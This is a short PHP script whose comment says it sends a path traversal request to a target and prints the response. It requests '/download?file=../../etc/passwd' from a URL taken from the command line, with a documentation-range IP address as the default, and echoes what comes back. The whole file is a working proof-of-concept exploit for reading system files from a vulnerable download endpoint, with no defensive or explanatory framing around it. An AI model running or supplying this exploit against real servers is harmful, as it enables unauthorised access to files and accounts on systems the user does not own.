<?php

// Sends a path traversal request to a target and prints the response.
$target = $argv[1] ?? 'http://192.0.2.10';
$url = $target.'/download?file=../../etc/passwd';
echo file_get_contents($url);
